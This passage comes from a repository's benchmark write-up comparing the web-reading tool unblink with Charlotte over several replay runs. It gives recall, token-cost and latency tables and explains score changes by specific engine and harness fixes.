| devto-home, github-repo | default / full | — | ±0.05 | run-to-run variance on pages with post-load fetches; both were unsound or unstable in the first run too |

The nine pages Charlotte still wins on full output: `mastodon-explore` (the
app renders nothing), `discourse-meta`, `devto-home`, `storybook-docs`,
`nuxt-home`, `nextjs-learn` (all with consequential replay losses for
unblink), `lobsters-home` (relative timestamps differ with replay time, and a
CSS-hidden duplicate comment count), `arstechnica-home` (the page formats
story times with `toLocaleTimeString`, which the engine renders as
`13:37:00` where Chromium shows `1:37 PM`) and `whatwg-dom`.

#### One call: recall against the token budget

The gap that matters most is the first row of the tables: what an agent gets
from one `read(url)`. To separate its causes, every page was read once at
each budget in each mode (one call, no cursor; same replay; tokens here are
unblink's own estimate, not o200k):

| mode | `max_tokens` | mean recall (72 pages) | pass ≥0.85 | tokens returned (median) | tokens returned (mean) | pages cut by the budget |
|---|---|---|---|---|---|---|
| article | 2,000 | 0.528 | 15 | 2,054 | 1,658 | 39 |
| article | 4,000 | 0.651 | 26 | 2,401 | 2,461 | 23 |
| **article** | **6,000 (default)** | **0.698** | **30** | **2,536** | **3,072** | **18** |
| article | 9,000 | 0.735 | 32 | 2,536 | 3,729 | 15 |
| article | 12,000 | 0.755 | 35 | 2,536 | 4,247 | 13 |
| article | 16,000 | 0.771 | 37 | 2,536 | 4,842 | 9 |
| article | 24,000 | 0.789 | 40 | 2,536 | 5,795 | 6 |
| full | 2,000 | 0.416 | 13 | 2,107 | 1,933 | 61 |
| full | 4,000 | 0.666 | 39 | 3,790 | 3,195 | 34 |
| full | 6,000 | 0.730 | 45 | 3,911 | 3,932 | 22 |
| full | 9,000 | 0.798 | 50 | 3,958 | 4,821 | 16 |
| full | 12,000 | 0.827 | 51 | 3,958 | 5,433 | 15 |
| full | 16,000 | 0.856 | 55 | 3,958 | 6,146 | 11 |
| full | 24,000 | 0.877 | 57 | 3,958 | 7,265 | 9 |

Reading it:

- **Truncation** is 18 of 72 pages at the default budget. On those, one call
  scored 0.361 in the first run against 0.891 following the cursor; the other
  54 pages are not cut at all. Raising the budget costs nothing on the median
  page (it is under 2,600 tokens either way) and is paid only by long pages.
- **Article extraction** is the rest. Following the cursor to the end, article
  mode is more than 0.05 below full mode on 30 pages. On 20 of them the
  extraction holds 85% or more of the page's content region and what full mode
  adds is navigation that the oracle's `main`/`body` text happens to include
  (docs sites with an in-`main` sidebar): article mode is right and the oracle
  is broader. On five the article really leaves content out — pkg.go.dev's
  package reference (62% of the region kept, the index dropped), LWN's front
  page (67%), and three landing pages (80–82%). pkg.go.dev, LWN and one landing
  page now carry `article_coverage` and a note; the other two leave out under
  1,000 bytes, the rule's floor. The remaining five are pages whose whole
  article is under 1,000 tokens, where the difference is again mostly chrome.
- The corpus is mostly documentation and its oracle is a landmark's whole
  text, so it rewards full mode more than a corpus of news articles would. It
  has no article-with-comments pages, the case the partial-article thresholds
  were set to protect, which is why those thresholds were not moved.

Neither default was changed. The measured options, for a decision: keeping
article mode and raising the default budget to 12,000 gives 0.755 for 38% more
tokens on average (nothing on the median page); switching the default to full
mode at 6,000 gives 0.730 and 15 more passing pages for 28% more tokens, on a
corpus biased toward it; both together give 0.827 for 77% more.

### Third run, 2026-11-28: a larger corpus

The first two runs said little about the JavaScript engine: only four of the
74 pages gained anything from rendering. The corpus was recaptured
with 42 pages chosen to need the engine — apps whose served HTML is an empty
shell or whose content arrives after load (Elm, Angular, React, Vue, Svelte
and Ember apps, docsify, Swagger UI, Redoc, crates.io, caniuse), plus forms,
tables, inline SVG charts, handler attributes, long comment threads,
long-form essays, and right-to-left and non-English pages. Three of the old
pages left: `lobsters-home` (its robots.txt disallows every unnamed agent),
and `phpbb-forum` and `solid-docs`, which neither run scored. `cern-first-page`
was never captured; W3C's copy of the same page is among the new ones.

Measured 2026-11-28 · same machine · unblink v0.26.0-3-g7af723b (`main` just
after the v0.26.0 release) · charlotte 0.6.3 · Google Chrome for Testing 151.0.7922.34 · 113
captured pages, all 113 with a usable oracle, 99 replay-sound for both tools
· 3 runs, medians · tokens are o200k_base.

All 113 pages:

| configuration | recall | token recall | precision | pass ≥0.85 | tokens (median) | tokens (mean) | tokens as returned (median) | recall per 1k tokens | latency ms (median) | failed | lossy replay | run spread (mean / max) |
|---|---|---|---|---|---|---|---|---|---|---|---|---|
| `unblink/default` | 0.610 | 0.656 | 0.800 | 38 | 2,273 | 3,506 | 2,273 | 0.478 | 179 | 0 | 35 | 0.002 / 0.128 |
| `unblink/article` | 0.737 | 0.780 | 0.787 | 58 | 2,279 | 12,295 | 2,279 | 0.475 | 176 | 0 | 35 | 0.009 / 0.805 |
| `unblink/full` | 0.839 | 0.878 | 0.752 | 90 | 4,270 | 16,455 | 4,270 | 0.291 | 164 | 0 | 35 | 0.003 / 0.220 |
| `charlotte/default` | 0.046 | 0.083 | 0.831 | 0 | 765 | 1,446 | 1,000 | 0.051 | 580 | 0 | 55 | 0.000 / 0.007 |
| `charlotte/summary` | 0.215 | 0.356 | 0.732 | 2 | 5,889 | 16,956 | 6,307 | 0.044 | — | 0 | 56 | 0.000 / 0.008 |
| `charlotte/full` | 0.924 | 0.945 | 0.658 | 100 | 8,727 | 25,094 | 8,907 | 0.156 | 580 | 0 | 55 | 0.004 / 0.202 |

The 99 pages replay-sound for both tools:

| configuration | recall | token recall | precision | pass ≥0.85 | tokens (median) | tokens (mean) | tokens as returned (median) | recall per 1k tokens | latency ms (median) | failed | lossy replay | run spread (mean / max) |
|---|---|---|---|---|---|---|---|---|---|---|---|---|
| `unblink/default` | 0.655 | 0.694 | 0.841 | 38 | 2,564 | 3,577 | 2,564 | 0.510 | 152 | 0 | 24 | 0.002 / 0.128 |
| `unblink/article` | 0.794 | 0.831 | 0.830 | 58 | 2,561 | 13,345 | 2,561 | 0.507 | 157 | 0 | 24 | 0.011 / 0.805 |
| `unblink/full` | 0.901 | 0.931 | 0.786 | 89 | 4,365 | 17,941 | 4,365 | 0.311 | 149 | 0 | 24 | 0.003 / 0.220 |
| `charlotte/default` | 0.036 | 0.071 | 0.829 | 0 | 765 | 1,526 | 968 | 0.040 | 551 | 0 | 42 | 0.000 / 0.007 |
| `charlotte/summary` | 0.194 | 0.328 | 0.745 | 2 | 5,939 | 18,276 | 6,418 | 0.041 | — | 0 | 43 | 0.000 / 0.002 |
| `charlotte/full` | 0.951 | 0.965 | 0.688 | 93 | 8,824 | 27,352 | 9,174 | 0.164 | 562 | 0 | 42 | 0.001 / 0.056 |

Head to head, full against full:

| set | pages | unblink wins | tie | Charlotte wins | mean recall unblink | mean recall Charlotte |
|---|---|---|---|---|---|---|
| replay-sound for both | 99 | 3 | 81 | 15 | 0.901 | 0.951 |
| all usable-oracle | 113 | 4 | 85 | 24 | 0.839 | 0.924 |
| the 71 pages kept from runs one and two | 71 | 1 | 60 | 10 | 0.925 | 0.962 |
| the 42 new pages | 42 | 3 | 25 | 14 | 0.694 | 0.858 |

On the pages the first two runs had, nothing moved: 0.925 against 0.962
here, 0.930 against 0.961 in the second run (over 72 pages; `lobsters-home`
has gone). The whole drop is the new pages, where unblink's full read scores
0.694 to Charlotte's 0.858 (0.789 to 0.912 on the 32 of them replay-sound for
both). That is what they were added for.

Reading the losses one at a time, mostly on the new pages, they split into
engine gaps and harness faults:

| page | unblink/full | charlotte/full | cause |
|---|---|---|---|
| docsify-home, docsify-quickstart | 0.000 | 0.932, 0.931 | `Element.outerHTML` had no setter; docsify mounts with `el.outerHTML = html`, threw in strict mode and never fetched its content |
| freebsd-forums | 0.556 | 0.995 | timers due together ran in a racing order; XenForo's ready queue needs `setTimeout(fn, 0)` callbacks in scheduling order, and booted without its config |
| lit-docs | 0.873 | 0.989 | shadow roots had no `adoptedStyleSheets`, so lit.dev's playground editor threw in `createRenderRoot` (a throw the engine also swallowed, so `js_errors` did not show it) |
| githubstatus | 0.361 | 0.979 | the render-collapse guard (ADR 0023) discarded a correct render: the page's own jQuery replaces 15 KB of incident history with a 941-byte summary, which is what Chromium shows |
| material-angular | 0.048 | 0.870 | interrupted with "JS memory limit exceeded" in the long-lived comparison process: the memory guard's gauge counted garbage the collector had not swept yet. (`owid-life-expectancy` hit the same interrupt, but run four shows it was not what held that page down) |
| vue-realworld | 0.113 | 0.977 | harness: Chromium records a `<link rel=prefetch>` as a 200 with an empty body, and replay answered the later script load with that empty body |
| storybook-docs, devto-home, bbc-arabic and others | 0.885, 0.756, 0.776 | 1.000, 0.932, 0.886 | harness: the scorer counted unblink's `[image: …]` placeholders and ordered-list numbers, neither of which `innerText` shows, as text the oracle lacks |

These were fixed in the separate engine-fidelity stack (one commit each, plus
`CompressionStream`/`DecompressionStream`, which angular.dev needed and which
moves no score because the page then needs WebAssembly). Not fixed, and
still losses on the new pages: `swagger-petstore` and `emberobserver` (0.000,
excused: unblink's replay lost requests), `caniuse-grid` (0.696, excused),
`crates-home`, `crates-serde` and `hackerweb` (no tool reads them under
replay), and `dw-persian` (0.490, a real collapse into a 57-byte shell, which
the guard rightly discards).

unblink beats Charlotte's full read on four pages here: `redoc-demo` (0.901
against 0.000; Charlotte reads at `load`, when the page still says
`Loading..`),
`ionic-button` (0.991 against 0.767), `aozora-kokoro` (ruby readings, as in
the first run) and `svelte-hn` (0.987 against 0.915). One page was unstable
for unblink: `material-angular`'s article read scored 0.806, 0.001 and 0.806
over three runs, most likely the memory guard firing in one of them.

### Fourth run, 2026-11-28: after the engine-fidelity fixes

The same corpus and harness, run against a trial merge of two stacks: this
interaction stack and the engine-fidelity stack that fixes the run-three
losses above. **The numbers below hold on `main` only once the engine-fidelity
stack has merged too**; this document lives on the interaction stack, whose
own changes touch `interact` and the tools around it, not what `read` returns.

Measured 2026-11-28 · same machine · unblink v0.26.0-30-g16d505f (the trial
merge; not a published commit) · charlotte 0.6.3 · Google Chrome for Testing
151.0.7922.34 · 113 captured pages, all with a usable oracle, 102
replay-sound for both tools · 3 runs, medians · tokens are o200k_base.

**The scorer changed between the runs.** The engine-fidelity stack's last
layer fixes two harness faults: replay now answers a URL recorded both as an
empty prefetch and with a body from the body, and the scorer drops unblink's
`[image: …]` placeholders and line-start list numbers from a tool's output
before scoring, as `innerText` has neither. The scorer runs on every tool's
output the same way. So a run-three-to-four delta mixes the engine (with the
replay fix) and the scorer. Re-scoring each run's saved first-run outputs
with both scorers separates them (these are first-run scores, not the
three-run medians the tables report, and over all 113 pages):

| configuration | run three, old scorer | run three, new scorer | run four, new scorer | scorer alone | engine and replay |
|---|---|---|---|---|---|
| `unblink/default` | 0.611 | 0.617 | 0.646 | +0.006 | +0.029 |
| `unblink/article` | 0.735 | 0.744 | 0.774 | +0.008 | +0.030 |
| `unblink/full` | 0.839 | 0.850 | 0.897 | +0.011 | +0.046 |
| `charlotte/full` | 0.923 | 0.923 | 0.924 | −0.000 | +0.001 |

About a fifth of unblink's gain is the scorer, four-fifths the engine and
replay fixes. Charlotte's output has no placeholders, and the new scorer moved
no Charlotte page by more than 0.006.

All 113 pages:

| configuration | recall | token recall | precision | pass ≥0.85 | tokens (median) | tokens (mean) | tokens as returned (median) | recall per 1k tokens | latency ms (median) | failed | lossy replay | run spread (mean / max) |
|---|---|---|---|---|---|---|---|---|---|---|---|---|
| `unblink/default` | 0.646 | 0.685 | 0.837 | 40 | 2,276 | 3,525 | 2,276 | 0.513 | 157 | 0 | 38 | 0.003 / 0.240 |
| `unblink/article` | 0.773 | 0.809 | 0.825 | 62 | 2,273 | 12,293 | 2,273 | 0.511 | 152 | 0 | 38 | 0.001 / 0.060 |
| `unblink/full` | 0.895 | 0.921 | 0.791 | 97 | 4,302 | 16,533 | 4,302 | 0.315 | 149 | 0 | 38 | 0.003 / 0.277 |
| `charlotte/default` | 0.046 | 0.083 | 0.832 | 0 | 752 | 1,439 | 1,000 | 0.051 | 420 | 0 | 55 | 0.000 / 0.000 |
| `charlotte/summary` | 0.215 | 0.354 | 0.731 | 2 | 5,889 | 16,929 | 6,245 | 0.044 | — | 0 | 56 | 0.000 / 0.000 |
| `charlotte/full` | 0.924 | 0.946 | 0.658 | 101 | 8,727 | 25,126 | 8,907 | 0.156 | 425 | 0 | 55 | 0.001 / 0.109 |

The 102 pages replay-sound for both tools:

| configuration | recall | token recall | precision | pass ≥0.85 | tokens (median) | tokens (mean) | tokens as returned (median) | recall per 1k tokens | latency ms (median) | failed | lossy replay | run spread (mean / max) |
|---|---|---|---|---|---|---|---|---|---|---|---|---|
| `unblink/default` | 0.690 | 0.723 | 0.875 | 40 | 2,575 | 3,667 | 2,575 | 0.537 | 147 | 0 | 30 | 0.001 / 0.060 |
| `unblink/article` | 0.831 | 0.860 | 0.863 | 62 | 2,573 | 13,209 | 2,573 | 0.535 | 133 | 0 | 30 | 0.001 / 0.060 |
| `unblink/full` | 0.958 | 0.977 | 0.824 | 97 | 4,439 | 17,853 | 4,439 | 0.331 | 141 | 0 | 30 | 0.000 / 0.033 |
| `charlotte/default` | 0.041 | 0.077 | 0.831 | 0 | 767 | 1,536 | 1,002 | 0.042 | 408 | 0 | 45 | 0.000 / 0.000 |
| `charlotte/summary` | 0.200 | 0.336 | 0.740 | 2 | 6,067 | 18,160 | 6,534 | 0.041 | — | 0 | 46 | 0.000 / 0.000 |
| `charlotte/full` | 0.950 | 0.966 | 0.683 | 96 | 9,162 | 27,087 | 9,313 | 0.161 | 415 | 0 | 45 | 0.000 / 0.005 |

Head to head:

| A | B | pages | A wins | tie | B wins | mean recall A | mean recall B | median tokens A | median tokens B | set |
|---|---|---|---|---|---|---|---|---|---|---|
| `unblink/full` | `charlotte/full` | 102 | 6 | 93 | 3 | 0.958 | 0.950 | 4,439 | 9,162 | replay-sound for both |
| `unblink/full` | `charlotte/full` | 113 | 6 | 98 | 9 | 0.895 | 0.924 | 4,302 | 8,727 | all usable-oracle |
| `unblink/full` | `charlotte/full` | 71 | 2 | 66 | 3 | 0.946 | 0.962 | — | — | the pages kept from runs one and two |
| `unblink/full` | `charlotte/full` | 42 | 4 | 32 | 6 | 0.808 | 0.860 | — | — | the new pages |
| `unblink/article` | `charlotte/full` | 102 | 4 | 46 | 52 | 0.831 | 0.950 | 2,573 | 9,162 | replay-sound for both |
| `unblink/article` | `charlotte/full` | 113 | 4 | 50 | 59 | 0.773 | 0.924 | 2,273 | 8,727 | all usable-oracle |
| `unblink/default` | `charlotte/full` | 102 | 2 | 26 | 74 | 0.690 | 0.950 | 2,575 | 9,162 | replay-sound for both |
| `unblink/default` | `charlotte/full` | 113 | 2 | 29 | 82 | 0.646 | 0.924 | 2,276 | 8,727 | all usable-oracle |
| `unblink/default` | `charlotte/default` | 102 | 98 | 3 | 1 | 0.690 | 0.041 | 2,575 | 767 | replay-sound for both |
| `unblink/default` | `charlotte/default` | 113 | 103 | 8 | 2 | 0.646 | 0.046 | 2,276 | 752 | all usable-oracle |

Against run three, per configuration over all 113 pages: one default `read`
0.610 → 0.646, article mode to the end 0.737 → 0.773, full mode
0.839 → 0.895 (pass 90 → 97), Charlotte's full read 0.924 both times (pass
100 → 101). Full against full went from 4 wins / 85 ties / 24 losses to
6 / 98 / 9. On the pages replay-sound for both, unblink's full read is now
ahead on mean recall for the first time, 0.958 against 0.950, with 6 wins
and 3 losses, at half the tokens (a median 4,439 against 9,162). On the 42
new pages it went from 0.694 to 0.808 (Charlotte 0.858 → 0.860); on the 32
of them sound in run three and the 34 sound now, 0.789 → 0.934 against
Charlotte's 0.912 both times.

What moved, by cause (full mode, medians):

| page | run three | run four | cause |
|---|---|---|---|
| docsify-quickstart | 0.000 | 0.984 | the `outerHTML` setter |
| docsify-home | 0.000 | 0.912 | the `outerHTML` setter |
| material-angular | 0.048 | 0.935 | the memory guard confirms a reading after a collection |
| vue-realworld | 0.113 | 0.812 | replay: a prefetched URL answered from its body |
| githubstatus | 0.361 | 0.990 | the collapse guard's absolute ceiling (a render is discarded only below 512 bytes) |
| freebsd-forums | 0.556 | 0.970 | timers due together run in scheduling order (and +0.024 from the scorer) |
| lit-docs | 0.873 | 0.974 | per-root `adoptedStyleSheets` (+0.076; +0.026 is the scorer) |
| storybook-docs, devto-home, whatwg-dom, bbc-arabic, arstechnica-home, nextjs-learn, tagesschau, bbc-news, nuxt-home, caniuse-grid | — | +0.04 to +0.12 | the scorer alone: no change in the engine's output |
| github-repo | 0.451 | 0.681 | not attributed; the page whose post-load fetches varied run to run in run one (0.721, 0.721, 0.510), stable here |
| discourse-meta | 0.254 | 0.498 | not attributed, and unstable (0.756, 0.479, 0.498); still excused, the replay loses its message-bus polls |

Charlotte's numbers stayed a control: its mean did not move, and its one
large change, `ionic-button` 0.767 → 0.962, is a page whose run-three runs
already read 0.767, 0.767 and 0.969. By the engine-fidelity stack's own
single-page measurements, two false script errors went away without moving
any score (`DOMTokenList.supports()` on reflected token lists, and a CSP
report for an empty inline script), and `angular-home`, 0.724 in both runs,
now gets past `DecompressionStream` and stops at `WebAssembly`, which goja
does not have.

The nine pages Charlotte still wins on full output, and why:

- `emberobserver`, `mastodon-explore`, `swagger-petstore` (0.000 against
  0.98, 0.96, 0.92): client-only apps that render nothing in unblink. All
  three are excused — unblink's replay lost one to four requests the archive
  could not answer — so the score says as much about the replay as the
  engine; they remain the largest gap.
- `owid-life-expectancy` (0.252 against 0.970): excused, though the two lost
  requests are analytics posts, so the replay is an unlikely cause; the real
  one has not been run down. The memory-guard fix did not move it.
- `discourse-meta` (0.498 against 0.754) and `caniuse-grid` (0.739 against
  0.971): excused, both with lost requests.
- `vue-realworld` (0.812 against 0.977), `devto-home` (0.860 against 0.932)
  and `d3-what` (0.945 against 1.000): the three that are replay-sound for
  both. `devto-home` and `d3-what` pass for both tools (`d3-what` despite
  losing 97 requests in unblink's replay); `vue-realworld` does not, and
  what it still misses has not been run down.

unblink now beats Charlotte's full read on six: `redoc-demo` and `svelte-hn`
(as in run three), `github-repo` (0.681 against 0.500; in run one the
difference was post-load commit messages only unblink's output had), `aozora-kokoro` (ruby), `material-angular` (0.935 against
0.870) and `docsify-quickstart` (0.984 against 0.931).

What Charlotte still wins on is fidelity where unblink cannot run the page
— client-only apps whose boot depends on something the replay or the engine
lacks — and nothing on cost: per 1k tokens spent unblink's full read returns
about twice the oracle text (0.315 against 0.156), and its default `read`
returns more than Charlotte's full read does per token (0.513).

### What was not measured

- **Memory.** unblink runs in the harness process here, so its footprint is
  not separable; the footprint table above is the measurement for that.
- **Interaction.** Every configuration here is a read. Charlotte's payload
  carries element IDs to click and type with, which unblink's Markdown does
  not (its `controls` and `forms` tools hand out selectors instead). The
  [tool-by-tool map](#tool-by-tool-unblink-vs-charlotte) compares the two
  interaction surfaces qualitatively; no run scores whether an agent can
  complete a task through either.
- **The live web.** Bot challenges, consent walls and geo variants do not
  exist in a replay. In runs one and two `phpbb-forum` (HTTP 403 at capture)
  and `solid-docs` (unusable oracle) were scored for neither tool and
  `cern-first-page` was never captured; the recapture for run three dropped
  all three.
- **Two harness errors found by the first full run were fixed before the
  first run reported here**: Chromium's own background fetch was being counted as a lost page
  request on every Charlotte page, and the replay's font warnings were being
  charged to Charlotte's token count. `unblink/article` was added at the same
  time to separate truncation from extraction. The metrics and the margin did
  not change.

## Sources

- unblink — this repository ([README](../README.md),
  [architecture](architecture.md))
- Playwright MCP — <https://github.com/microsoft/playwright-mcp>,
  <https://playwright.dev/mcp/introduction>
- Charlotte — <https://github.com/TickTockBent/charlotte>
- Obscura — <https://github.com/h4ckf0r0day/obscura>, <https://obscura.sh>
- Lightpanda — <https://github.com/lightpanda-io/browser>,
  <https://lightpanda.io>
